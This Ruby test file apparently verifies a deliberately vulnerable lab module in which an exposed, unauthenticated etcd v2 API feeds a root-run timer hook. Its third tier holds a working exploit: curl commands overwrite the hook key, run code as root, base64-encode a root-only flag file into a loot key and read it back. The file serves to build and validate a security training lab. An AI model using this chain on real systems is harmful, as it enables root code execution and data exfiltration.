require 'shellwords'
require 'json'
require 'base64'
require_relative '../../../../../lib/post_provision_test'

class EtcdWritableJobHookTest < PostProvisionTest
  JOB_SCRIPT = '/usr/local/sbin/ops-backup-job'.freeze
  JOB_LOG    = '/var/log/ops-backup.log'.freeze
  HOOK_MARK  = 'pre-hook ok'.freeze

  def initialize
    self.module_name = 'etcd_writable_job_hook'
    self.module_path = get_module_path(__FILE__)
    super
  end

  # Inputs: key_prefix, port, strings_to_leak and leaked_filenames each drive an
  # assertion below. The etcd service's own listen_address and enable_v2 are
  # read from its final inputs, which hold what this module appended.
  def test_module
    super

    prefix    = self.json_inputs['key_prefix']&.first
    port      = self.json_inputs['port']&.first
    flag_text = (self.json_inputs['strings_to_leak'] || []).first
    filename  = (self.json_inputs['leaked_filenames'] || []).first
    flag_path = filename ? "/root/#{filename}" : nil
    etcd      = get_json_inputs('etcd')
    listens   = (etcd['listen_address'] || []).reject(&:empty?)
    v2_values = (etcd['enable_v2'] || []).map { |v| v.to_s.downcase }
    keys      = %w[schedule target pre_hook]
    base      = (prefix && port) ? "http://127.0.0.1:#{port}/v2/keys#{prefix}" : nil

    tier(1) do
      test_local_command('job script installed, root-owned',
                         "stat -c '%U:%G %a' #{JOB_SCRIPT}", 'root:root 755')
      test_local_command('timer unit exists and is enabled',
                         'systemctl is-enabled ops-backup-hook.timer', 'enabled')
      test_local_command('job runs as root',
                         'systemctl show ops-backup-hook.service -p User', 'User=root')
      if prefix && port
        test_local_command('job script reads the configured key prefix and port',
                           "grep -F 'http://127.0.0.1:#{port}/v2/keys#{prefix}' #{JOB_SCRIPT}", prefix)
      end

      # The etcd service's inputs must hold what this module asked for.
      if listens.include?('0.0.0.0')
        pass_check('etcd inputs include listen_address 0.0.0.0')
      else
        fail_check('etcd inputs include listen_address 0.0.0.0', "etcd listen_address inputs: #{listens.inspect}")
      end
      if v2_values.include?('true')
        pass_check('etcd inputs include enable_v2 true')
      else
        fail_check('etcd inputs include enable_v2 true', "etcd enable_v2 inputs: #{v2_values.inspect}")
      end
      # port is a copy of the service's; they must agree or the job points nowhere.
      if etcd['port']&.first.to_s == port.to_s
        pass_check('module port matches the etcd service port')
      else
        fail_check('module port matches the etcd service port',
                   "module port #{port.inspect}, etcd service port #{etcd['port']&.first.inspect}")
      end

      if base
        keys.each do |k|
          test_local_command("key #{prefix}/#{k} exists over the v2 API",
                             "curl -s -m 5 #{base}/#{k}", '"value"')
        end
      end

      if flag_path
        test_local_command('flag is root-only',
                           "stat -c '%U:%G %a' #{Shellwords.escape(flag_path)}", 'root:root 600')
        if flag_text
          test_local_command('flag holds the string to leak',
                             "cat #{Shellwords.escape(flag_path)}", flag_text)
        end
      end
    end

    tier(2) do
      test_service_up(port: port.to_i) if port
      test_local_command('timer is active', 'systemctl is-active ops-backup-hook.timer', 'active')
      if base
        test_local_command('pre_hook holds the default command',
                           "curl -s -m 5 #{base}/pre_hook", HOOK_MARK)
      end
      # The timer fires every minute; wait up to 100 s for a run to record the marker.
      poll = "for i in $(seq 1 50); do grep -qF #{Shellwords.escape(HOOK_MARK)} #{JOB_LOG} 2>/dev/null " \
             "&& echo HOOK_RAN && break; sleep 2; done; tail -n 5 #{JOB_LOG} 2>&1"
      out = run_vagrant_ssh(poll, timeout: 150)
      if out[:stdout].include?('HOOK_RAN')
        pass_check('job ran the default hook (marker in the job log)')
      else
        fail_check('job ran the default hook (marker in the job log)',
                   "no '#{HOOK_MARK}' in #{JOB_LOG} after 100 s",
                   evidence: "--- stdout\n#{out[:stdout]}\n--- stderr\n#{out[:stderr]}")
      end
    end

    # Tier 3 (exploit): the whole kill chain from the attacker VM. etcd listens
    # on 0.0.0.0 with the v2 API enabled, so an unauthenticated attacker can PUT
    # a new value to the pre_hook key the root timer trusts. We set it to a
    # command that (as root) reads the root-only flag and writes it, base64'd,
    # plus `uid`, back into a second etcd key. Within a minute the timer runs it;
    # the attacker then reads that key and recovers the flag it could never read
    # directly. base64 keeps a multi-line/quoted flag clean through the v2 JSON
    # reply and both shells. uid=0 in the reply proves the job ran as root, which
    # is the <privilege>root_rwx this module declares.
    tier(3) do
      name = 'etcd writable pre_hook gives root RCE and flag exfiltration'
      if base.nil? || flag_text.nil? || flag_path.nil?
        skip_check(name, 'key_prefix/port or flag inputs absent; cannot drive the exploit', tier: 3)
      else
        resolved = resolve_attacker(name, nil, nil, 3)
        if resolved
          _attacker, attacker_ip, rhost = resolved
          loopback = "http://127.0.0.1:#{port}/v2/keys#{prefix}"
          remote   = "http://#{rhost}:#{port}/v2/keys#{prefix}"
          marker   = "SECGEN_PWN_#{Time.now.to_i}_#{rand(100000)}"

          # Runs as root inside `sh -c "$HOOK"` on the target once the timer fires.
          hook = %Q(curl -fs -m 10 -X PUT #{loopback}/loot ) +
                 %Q(--data-urlencode "value=#{marker} uid=$(id -u) ) +
                 %Q(b64=$(base64 -w0 #{flag_path} 2>/dev/null)" -o /dev/null)

          # Attacker overwrites the trusted key over the unauthenticated v2 API.
          put_cmd = "curl -fs -m 10 -X PUT #{Shellwords.escape("#{remote}/pre_hook")} " \
                    "--data-urlencode #{Shellwords.escape("value=#{hook}")} -o /dev/null " \
                    "&& echo PUT_OK || echo PUT_FAIL"
          put = run_on_system(attack_system, put_cmd, timeout: 30)
          add_evidence('attacker_put', "echo #{Shellwords.escape(put[:stdout].to_s + put[:stderr].to_s)}")

          unless put[:stdout].to_s.include?('PUT_OK')
            fail_check(name, "could not PUT the pre_hook key over the v2 API from the attacker",
                       evidence: "--- stdout\n#{put[:stdout]}\n--- stderr\n#{put[:stderr]}", tier: 3)
            next
          end

          # Poll the loot key from the attacker until the timer has run our hook.
          poll = "for i in $(seq 1 30); do B=$(curl -fs -m 5 #{Shellwords.escape("#{remote}/loot")}); " \
                 "case \"$B\" in *#{marker}*) printf '%s' \"$B\"; exit 0;; esac; sleep 5; done; printf '%s' \"$B\""
          res  = run_on_system(attack_system, poll, timeout: 200)
          body = res[:stdout].to_s
          add_evidence('attacker_loot_read', "echo #{Shellwords.escape(body[0, 4000])}")

          # The guest-agent transport can append terminal control bytes (seen:
          # a trailing ESC[3J) to captured stdout, so JSON.parse on the raw
          # reply is unreliable. Pull the loot value out textually instead: the
          # marker, uid and base64 flag are all plain ASCII in the v2 reply and
          # the value holds no double-quote of its own. Fall back to the whole
          # cleaned reply if the quote extraction misses.
          clean = body.gsub(/\e\[[0-9;?]*[ -\/]*[@-~]/, '')
          value = clean[/"value"\s*:\s*"([^"]*)"/, 1] || clean

          unless value.include?(marker)
            fail_check(name, "flag not exfiltrated to the loot key within ~150 s (timer may not have run the hook)",
                       evidence: "--- loot GET body\n#{body}", tier: 3)
            next
          end

          uid_root   = !(value =~ /\buid=0\b/).nil?
          b64        = value[/b64=([A-Za-z0-9+\/]+={0,2})/, 1]
          leaked     = b64 ? (Base64.decode64(b64) rescue '') : ''
          flag_shown = leaked.include?(flag_text)
          if uid_root && flag_shown
            pass_check(name, "attacker PUT the pre_hook key over the unauthenticated v2 API from #{attacker_ip}; " \
                             "the root timer ran it (uid=0) and the root-only flag came back through the loot key", tier: 3)
          else
            fail_check(name, "loot key reached but proof incomplete " \
                             "(uid=0: #{uid_root}, flag recovered: #{flag_shown})",
                       evidence: "--- loot value\n#{value}", tier: 3)
          end
        end
      end
    end
  end
end

EtcdWritableJobHookTest.new.run
